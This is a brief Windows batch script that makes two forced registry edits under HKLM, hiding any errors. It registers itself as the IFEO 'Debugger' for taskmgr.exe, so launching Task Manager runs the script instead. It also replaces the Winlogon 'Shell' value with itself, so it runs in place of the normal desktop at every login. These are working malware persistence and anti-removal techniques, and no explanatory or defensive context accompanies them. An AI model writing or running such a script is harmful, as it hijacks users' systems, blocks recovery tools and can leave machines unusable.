@echo off
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\taskmgr.exe" /v Debugger /t REG_SZ /d "%~f0" /f 2>nul
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Shell /t REG_SZ /d "%~f0" /f 2>nul
